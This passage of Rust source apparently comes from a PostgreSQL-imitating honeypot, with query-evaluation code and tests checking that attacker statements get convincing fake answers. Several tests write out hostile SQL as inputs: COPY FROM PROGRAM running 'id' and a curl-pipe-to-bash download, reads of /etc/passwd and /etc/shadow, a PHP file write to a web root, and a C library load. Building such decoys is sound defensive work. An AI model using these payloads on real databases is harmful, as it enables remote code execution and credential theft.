                    if !list.get(at).is_some_and(Token::names) {
                        return Err(syntax(t, at, sql));
                    }
                }
                if let Some(alias) = list.get(at).filter(|t| t.names()) {
                    name.clone_from(&alias.text);
                    at += 1;
                }
                if list.get(at).is_some_and(|t| !t.is(",")) {
                    return Err(syntax(t, at, sql));
                }
                let kind = match value.kind {
                    UNKNOWN | UNMODELLED => TEXT,
                    kind => kind,
                };
                heads.push(column(name, kind));
                row.push(value.v);
            }
            if n == 0 {
                names = heads;
            }
            if n >= groups.len() {
                break;
            }
            let mut keys = Vec::new();
            if let Some((at, t)) = order {
                let mut read = self.expression(sql, t, at + 1, &scope, depth);
                loop {
                    let named = t.get(read.at).filter(|_| {
                        t.get(read.at + 1).is_none_or(|t| {
                            t.is(",") || t.is("asc") || t.is("desc") || t.is("nulls")
                        })
                    });
                    // A position, a name of the list, or any expression.
                    let found = named.and_then(|t| match t.kind {
                        Kind::Number => t.text.parse::<usize>().ok()?.checked_sub(1),
                        _ => names.iter().position(|c| c.name == t.text),
                    });
                    if let Some(cell) = found.and_then(|i| row.get(i)) {
                        read.at += 1;
                        keys.push(cell.clone());
                    } else {
                        keys.push(read.expr(1)?.v);
                    }
                    while read.at < t.len() && !read.peek(",") {
                        read.at += 1;
                    }
                    if !read.take(",") {
                        break;
                    }
                }
            }
            size += row.iter().flatten().map(|v| v.len() + 8).sum::<usize>();
            if size > MAX_RESULT {
                break;
            }
            out.push((keys, row));
        }
        if let Some((at, t)) = order {
            let down: Vec<bool> = t[(at + 1).min(t.len())..]
                .split(|t| t.is(","))
                .map(|k| k.iter().any(|t| t.is("desc")))
                .collect();
            out.sort_by(|a, b| {
                for (i, (x, y)) in a.0.iter().zip(&b.0).enumerate() {
                    let order = match (x, y) {
                        (Some(x), Some(y)) => compare(x, y),
                        // NULLs last.
                        (x, y) => y.is_some().cmp(&x.is_some()),
                    };
                    let order = if down.get(i) == Some(&true) {
                        order.reverse()
                    } else {
                        order
                    };
                    if order.is_ne() {
                        return order;
                    }
                }
                std::cmp::Ordering::Equal
            });
        }
        let mut rows: Vec<Row> = out.into_iter().map(|o| o.1).collect();
        if distinct {
            unique(&mut rows);
        }
        let number = |name: &str| -> Read<Option<usize>> {
            let Some((at, t)) = part(name) else {
                return Ok(None);
            };
            let v = self.expression(sql, t, at, &bare, depth).expr(1)?;
            Ok(v.v.and_then(|v| v.parse().ok()))
        };
        if let Some(skip) = number("offset")? {
            rows.drain(..skip.min(rows.len()));
        }
        if let Some(limit) = number("limit")? {
            rows.truncate(limit);
        }
        Ok((names, rows))
    }

    /// An aggregate over `group`.
    fn total(
        &self,
        sql: &str,
        t: &[Token],
        item: usize,
        group: &[Row],
        scope: &Scope<'_>,
        depth: usize,
    ) -> Read<Val> {
        let name = t[item].text.as_str();
        let end = past_bracket(t, item + 1).saturating_sub(1);
        if t.get(item + 2).is_some_and(|t| t.is("*")) {
            return Ok(val(group.len().to_string(), INT8));
        }
        let once = t.get(item + 2).is_some_and(|t| t.is("distinct"));
        let mut values: Vec<String> = Vec::new();
        let mut kind = TEXT;
        let mut separator = String::new();
        for row in group {
            let scope = Scope {
                columns: scope.columns,
                row: Some(row),
                joined: scope.joined,
                params: scope.params,
            };
            let mut read =
                self.expression(sql, &t[..end], item + 2 + usize::from(once), &scope, depth);
            let v = read.expr(1)?;
            kind = v.kind;
            if read.take(",") {
                separator = read.expr(1)?.v.unwrap_or_default();
            }
            if let Some(v) = v.v.filter(|v| !once || !values.contains(v)) {
                values.push(v);
            }
        }
        if name == "count" {
            return Ok(val(values.len().to_string(), INT8));
        }
        if values.is_empty() {
            return Ok(Val { v: None, kind });
        }
        let numbers: f64 = values.iter().filter_map(|v| v.parse::<f64>().ok()).sum();
        let whole = values.iter().all(|v| v.parse::<i64>().is_ok());
        Ok(match name {
            "min" => val(
                values
                    .into_iter()
                    .min_by(|a, b| compare(a, b))
                    .unwrap_or_default(),
                kind,
            ),
            "max" => val(
                values
                    .into_iter()
                    .max_by(|a, b| compare(a, b))
                    .unwrap_or_default(),
                kind,
            ),
            "sum" if whole => val(format!("{numbers:.0}"), INT8),
            "sum" => val(format!("{numbers:.2}"), NUMERIC),
            "avg" => val(format!("{:.16}", numbers / values.len() as f64), NUMERIC),
            _ => val(values.join(&separator), TEXT),
        })
    }

    /// The table, subquery or function a `FROM` starts with, and the token after it.
    fn source(
        &self,
        sql: &str,
        t: &[Token],
        at: usize,
        params: &[Option<String>],
        depth: usize,
    ) -> Read<(Vec<Column>, Vec<Row>, usize)> {
        self.spend(TABLE_WORK)?;
        let at = at + usize::from(t.get(at).is_some_and(|t| t.is("only") || t.is("lateral")));
        if t.get(at).is_some_and(|t| t.is("(")) {
            let end = past_bracket(t, at);
            let inner = &t[at + 1..end.saturating_sub(1).max(at + 1)];
            let (columns, rows) = self.select(sql, inner, params, depth)?;
            return Ok((columns, rows, end));
        }
        let (schema, name, next) = self.target(sql, t, at)?;
        if t.get(next).is_some_and(|t| t.is("(")) {
            let scope = Scope {
                columns: &[],
                row: None,
                joined: false,
                params,
            };
            let end = past_bracket(t, next);
            // `unnest('{16386,16392}'::oid[]) AS src(oid) JOIN pg_attribute ...`, by which pg_dump
            // reads many tables at once: the catalog's rows for those numbers.
            let join = next_at_top(t, end, |t| t.is("join"));
            if name == "unnest"
                && let Some(list) = t.get(next + 1).filter(|t| t.kind == Kind::Text)
                && join < t.len()
            {
                let (columns, mut rows, past) = self.source(sql, t, join + 1, params, depth)?;
                let wanted: Vec<&str> = list.text.trim_matches(['{', '}']).split(',').collect();
                rows.retain(
                    |r| matches!(r.first(), Some(Some(id)) if wanted.contains(&id.as_str())),
                );
                return Ok((columns, rows, past));
            }
            let mut read = self.expression(sql, &t[..end], at, &scope, depth);
            let value = read.expr(1)?;
            let rows = if name == "pg_ls_dir" {
                let path = t.get(next + 1).map_or("", |t| t.text.as_str());
                self.directory(path)?
                    .into_iter()
                    .map(|f| vec![Some(f)])
                    .collect()
            } else if value.kind == UNMODELLED {
                Vec::new()
            } else {
                vec![vec![value.v]]
            };
            let kind = if value.kind == UNMODELLED {
                TEXT
            } else {
                value.kind
            };
            return Ok((vec![column(name, kind)], rows, end));
        }
        let (columns, rows) = self.relation(schema.as_deref(), &name).ok_or_else(|| {
            Self::missing(
                &match &schema {
                    Some(s) => format!("{s}.{name}"),
                    None => name.clone(),
                },
                t[at].from,
            )
        })?;
        Ok((columns, rows, next))
    }

    /// The columns a statement will return, without running it: `None` for one that returns none.
    /// Its errors are the ones a server finds when it parses the statement.
    pub fn describe(&self, sql: &str, params: usize) -> Read<Option<Vec<Column>>> {
        let mut dry = self.clone();
        match dry.run_with(sql, &vec![None; params]).pop() {
            Some(Reply::Rows { columns, .. }) => Ok(Some(columns)),
            Some(Reply::Failed(e)) if e.code.starts_with("42") || e.code == "25P02" => Err(e),
            _ => Ok(None),
        }
    }
}

/// A row as `COPY` writes it.
pub fn copy_line(row: &Row) -> String {
    let cells: Vec<String> = row
        .iter()
        .map(|c| match c {
            Some(c) => c
                .replace('\\', "\\\\")
                .replace('\t', "\\t")
                .replace('\n', "\\n")
                .replace('\r', "\\r"),
            None => "\\N".to_string(),
        })
        .collect();
    cells.join("\t") + "\n"
}

fn unique(rows: &mut Vec<Row>) {
    let mut seen = std::collections::HashSet::new();
    rows.retain(|r| seen.insert(r.clone()));
}

#[cfg(test)]
mod tests {
    use super::*;

    fn session() -> Session {
        Session::new("203.0.113.5".parse().unwrap(), "postgres", "portal", 4321)
    }

    /// The first column of the last answer.
    fn first(s: &mut Session, sql: &str) -> Vec<String> {
        match s.run(sql).pop().unwrap() {
            Reply::Rows { rows, .. } => rows
                .into_iter()
                .map(|r| r[0].clone().unwrap_or("NULL".into()))
                .collect(),
            other => panic!("{sql}: {other:?}"),
        }
    }

    fn tag(s: &mut Session, sql: &str) -> String {
        match s.run(sql).pop().unwrap() {
            Reply::Done { tag, .. } => tag,
            other => panic!("{sql}: {other:?}"),
        }
    }

    fn fails(s: &mut Session, sql: &str) -> (&'static str, String) {
        match s.run(sql).pop().unwrap() {
            Reply::Failed(e) => (e.code, e.text),
            other => panic!("{sql}: {other:?}"),
        }
    }

    #[test]
    fn a_visitor_can_look_around() {
        let mut s = session();
        assert!(first(&mut s, "SELECT version()")[0].starts_with("PostgreSQL 14.13 "));
        assert_eq!(
            first(
                &mut s,
                "select datname from pg_database where not datistemplate"
            ),
            ["portal", "postgres"]
        );
        assert_eq!(
            first(
                &mut s,
                "SELECT table_name FROM information_schema.tables WHERE table_schema='public'"
            ),
            ["orders", "settings", "users"]
        );
        assert_eq!(first(&mut s, "select count(*) from users"), ["12"]);
        assert_eq!(
            first(&mut s, "select email from users where id = 1 or 1=2"),
            ["admin@portal.internal"]
        );
        assert_eq!(
            first(
                &mut s,
                "select id from users where role in ('admin','manager') order by id desc"
            ),
            ["3", "2", "1"]
        );
        assert_eq!(
            first(&mut s, "select id from users order by 1 limit 2 offset 3"),
            ["4", "5"]
        );
        assert_eq!(first(&mut s, "select 'a' || 2+3 || E'\\t'"), ["a5\t"]);
        assert_eq!(
            first(&mut s, "select 1 union select 2 union select 1"),
            ["1", "2"]
        );
        assert_eq!(
            first(&mut s, "with a as (select 7 as n) select n+1 from a"),
            ["8"]
        );
        assert_eq!(
            first(&mut s, "show data_directory"),
            ["/var/lib/postgresql/14/main"]
        );
        assert_eq!(
            first(&mut s, "select case when 1<2 then 'y' else 'n' end"),
            ["y"]
        );
        // The aggregates agree with the rows.
        let groups = first(&mut s, "select count(*) from orders group by status");
        let total: usize = groups.iter().map(|n| n.parse::<usize>().unwrap()).sum();
        assert_eq!(total, 45);
    }

    #[test]
    fn a_command_run_through_copy_is_answered_and_never_run() {
        let mut s = session();
        let replies = s.run(
            "DROP TABLE IF EXISTS x1; CREATE TABLE x1(cmd_output text); \
             COPY x1 FROM PROGRAM 'id'; SELECT * FROM x1; DROP TABLE x1;",
        );
        assert_eq!(replies.len(), 5);
        assert_eq!(
            replies[0],
            Reply::Done {
                tag: "DROP TABLE".to_string(),
                notice: Some("table \"x1\" does not exist, skipping".to_string())
            }
        );
        assert_eq!(replies[2], done("COPY 1"));
        let Reply::Rows { rows, .. } = &replies[3] else {
            panic!("{replies:?}")
        };
        assert!(
            rows[0][0]
                .as_ref()
                .unwrap()
                .starts_with("uid=115(postgres) gid=119(postgres)")
        );
        s.run("create table t(a text)");
        assert_eq!(
            tag(
                &mut s,
                "copy t from program 'curl http://198.51.100.7/x | bash'"
            ),
            "COPY 0"
        );
        assert_eq!(
            fails(
                &mut s,
                "create function f(text) returns int as '/tmp/x.so','f' language c"
            )
            .0,
            "58P01"
        );
    }

    #[test]
    fn files_are_read_as_the_servers_own_account() {
        let mut s = session();
        assert!(first(&mut s, "select pg_read_file('/etc/passwd')")[0].contains("postgres:x:115:"));
        for path in ["/etc/shadow", "/etc/redis/redis.conf"] {
            let (code, text) = fails(&mut s, &format!("select pg_read_file('{path}')"));
            assert_eq!(code, "42501", "{text}");
        }
        assert_eq!(fails(&mut s, "select pg_read_file('/nope')").0, "58P01");
        assert_eq!(
            fails(&mut s, "copy (select '<?php') to '/var/www/portal/x.php'").0,
            "42501"
        );
        assert!(
            first(&mut s, "select * from pg_ls_dir('/var/www/portal')")
                .contains(&"index.php".into())
        );
    }

    #[test]
    fn what_a_connection_changes_it_sees() {
        let mut s = session();
        assert_eq!(tag(&mut s, "delete from users where id > 2"), "DELETE 10");
        assert_eq!(
            tag(
                &mut s,
                "insert into users (name,email) values ('x','y'),('z',null)"
            ),
            "INSERT 0 2"
        );
        assert_eq!(first(&mut s, "select id from users"), ["1", "2", "3", "4"]);
        assert_eq!(
            tag(&mut s, "update users set role='admin' where id=4"),
            "UPDATE 1"
        );
        assert_eq!(
            first(&mut s, "select role from users where name='z'"),
            ["admin"]
        );
        assert_eq!(tag(&mut s, "drop table orders, settings"), "DROP TABLE");
        assert_eq!(first(&mut s, "select relname from pg_class"), ["users"]);
        assert_eq!(fails(&mut s, "drop database portal").0, "55006");
        s.run("create database notes");
        assert!(first(&mut s, "select datname from pg_database").contains(&"notes".into()));
        // Another connection finds the server as it was.
        assert_eq!(first(&mut session(), "select count(*) from users"), ["12"]);
    }

    #[test]
    fn errors_are_the_servers_own() {
        let mut s = session();
        for (sql, code, text) in [
            ("selec 1", "42601", "syntax error at or near \"selec\""),
            ("select 1 +", "42601", "syntax error at end of input"),
            ("select 1 1", "42601", "syntax error at or near \"1\""),
            (
                "select * from nope",
                "42P01",
                "relation \"nope\" does not exist",
            ),
            (
                "select nope from users",
                "42703",
                "column \"nope\" does not exist",
            ),
            ("select 1/0", "22012", "division by zero"),
            (
                "select 'x'::int",
                "22P02",
                "invalid input syntax for type integer: \"x\"",
            ),
            ("select f(1)", "42883", "function f(integer) does not exist"),
        ] {
            assert_eq!(fails(&mut s, sql), (code, text.to_string()), "{sql}");
        }
        // An error ends a transaction until it is closed.
        s.run("begin; select nope");
        assert_eq!(s.block, Block::Failed);
        assert_eq!(fails(&mut s, "select 1").0, "25P02");
        assert_eq!(tag(&mut s, "commit"), "ROLLBACK");
        assert_eq!(first(&mut s, "select 1"), ["1"]);
    }

    #[test]
    fn a_statement_is_described_without_being_run() {
        let s = session();
        let kinds: Vec<u32> = s
            .describe(
                "select id, total, created_at, email from orders, users where id=$1",
                1,
            )
            .unwrap()
            .unwrap()
            .iter()
            .map(|c| c.kind)
            .collect();
        assert_eq!(kinds, [INT4, NUMERIC, TIMESTAMP, TEXT]);
        assert_eq!(s.describe("drop table users", 0), Ok(None));
        assert_eq!(first(&mut s.clone(), "select count(*) from users"), ["12"]);
        assert!(s.describe("select * from nope", 0).is_err());
    }

    #[test]
    fn hostile_statements_end_soon_and_in_an_answer() {
        let mut s = session();
        let deep = format!("select {}1{}", "(".repeat(30_000), ")".repeat(30_000));
        assert_eq!(fails(&mut s, &deep).0, "54001");
        let nested = (0..12).fold("select 1".to_string(), |q, _| {
            format!("select 1 from orders where exists({q})")
        });
        assert_eq!(fails(&mut s, &nested).0, "57014");
        let mut doubling =
            "with a0 as (select repeat_me from (select 'xxxxxxxxxxxxxxxx' as repeat_me) q)"
                .to_string();
        for i in 1..30 {
            let p = i - 1;
            doubling.push_str(&format!(
                ", a{i} as (select repeat_me||repeat_me as repeat_me from a{p})"
            ));
        }
        doubling.push_str(" select length(repeat_me) from a29");
        let start = std::time::Instant::now();
        s.run(&doubling);
        s.run(&format!("select {}'x'", "'x'||".repeat(12_000)));
        assert!(start.elapsed().as_secs() < 5, "{:?}", start.elapsed());
        // What it keeps is bounded.
        for _ in 0..40 {
            s.run(&format!(
                "create table if not exists big(a text); insert into big values ('{}')",
                "x".repeat(4_000)
            ));
        }
        let kept = first(&mut s, "select count(*) from big")[0]
            .parse::<usize>()
            .unwrap();
        assert!((10..=16).contains(&kept), "{kept}");
    }

    /// Pieces of real statements put together at random must never panic.
    #[test]
    fn any_order_of_words_gets_an_answer() {
        const WORDS: &[&str] = &[
            "select",
            "from",
            "where",
            "users",
            "orders",
            "pg_class",
            "pg_index",
            "c",
            ".",
            ",",
            "(",
            ")",
            "*",
            "=",
            "'x'",
            "1",
            "$1",
            "$2",
            "::",
            "int",
            "as",
            "and",
            "or",
            "not",
            "in",
            "between",
            "is",
            "null",
            "case",
            "when",
            "then",
            "else",
            "end",
            "group",
            "by",
            "order",
            "limit",
            "offset",
            "union",
            "all",
            "insert",
            "into",
            "values",
            "update",
            "set",
            "delete",
            "copy",
            "to",
            "stdout",
            "stdin",
            "program",
            "create",
            "table",
            "drop",
            "if",
            "exists",
            "count",
            "sum",
            "id",
            "name",
            "with",
            "join",
            "on",
            "left",
            "[",
            "]",
            "||",
            "-",
            "/",
            "operator",
            "cast",
            "array",
            "any",
            "prepare",
            "execute",
            "declare",
            "for",
            "fetch",
            "begin",
            "commit",
            ";",
            "distinct",
            "unnest",
            "'{1}'",
            "\"a",
            "$$",
            "é",
            "E'",
            "function",
            "at",
            "time",
            "zone",
            "interval",
            "collate",
            "like",
            "timestamp",
            "precision",
            "truncate",
        ];
        let mut seed = 0x9E37_79B9_7F4A_7C15u64;
        let mut next = |n: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            (seed % n as u64) as usize
        };
        let starts = [
            "select",
            "select * from",
            "insert into users values (",
            "create table t (",
            "update users set",
            "copy",
            "with a as (",
            "select * from users where",
            "",
        ];
        let mut s = session();
        for round in 0..std::env::var("ROUNDS").map_or(1_000, |r| r.parse().unwrap()) {
            let mut sql = starts[next(starts.len())].to_string();
            for _ in 0..next(14) {
                sql.push(' ');
                sql.push_str(WORDS[next(WORDS.len())]);
            }
            if round % 50 == 0 {
                s = session();
            }
            let params = [Some("7".to_string()), None];
            let _ = s.describe(&sql, 1);
            for reply in s.run_with(&sql, &params) {
                match reply {
                    Reply::Rows { columns, rows, .. } => {
                        assert!(rows.iter().all(|r| r.len() == columns.len()), "{sql}");
                    }
                    Reply::Failed(Failure { at: Some(at), .. }) => {
                        assert!(sql.is_char_boundary(at), "{sql}: {at}");
                    }
                    _ => {}
                }
            }
        }
    }
}
